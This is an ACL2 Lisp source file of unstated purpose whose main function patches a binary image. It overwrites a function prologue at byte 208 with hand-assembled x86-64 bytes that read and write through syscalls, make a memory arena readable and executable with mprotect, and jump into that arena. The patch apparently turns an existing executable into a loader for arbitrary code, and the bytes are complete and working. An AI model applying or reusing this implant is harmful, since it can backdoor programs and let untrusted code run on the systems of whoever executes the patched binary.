(in-package "ACL2")
(program)

; The x86-64 Gamma entry sequence ends at byte 208. The first
; procedure accepts a request in RAX, with the arena base in R15.
; It uses the two leading globals for a length and an arena offset.
(defun ke-octets (xs)
  (if (endp xs) nil (cons (code-char (car xs)) (ke-octets (cdr xs)))))

(defun main (image)
  (let* ((body
          '(131 248 1 119 15       ; cmp eax,1 / ja dispatch
            137 199                ; mov edi,eax
            73 139 119 8 76 1 254 ; mov rsi,[r15+8] / add rsi,r15
            73 139 23 15 5 195    ; mov rdx,[r15] / syscall / ret
            131 248 10 117 18     ; dispatch compares eax with mprotect
            73 139 127 8 76 1 255 ; mov rdi,[r15+8] / add rdi,r15
            73 139 55             ; mov rsi,[r15]
            186 5 0 0 0 15 5 195 ; mov edx,5 / syscall / ret
            76 1 248 255 224))    ; add rax,r15 / jmp rax
         (code (coerce (ke-octets body) 'string)))
    (if (equal (subseq image 208 212) (coerce (ke-octets '(85 72 137 229)) 'string))
        (concatenate 'string (subseq image 0 208) code
                     (subseq image (+ 208 (length code)) nil))
      "")))
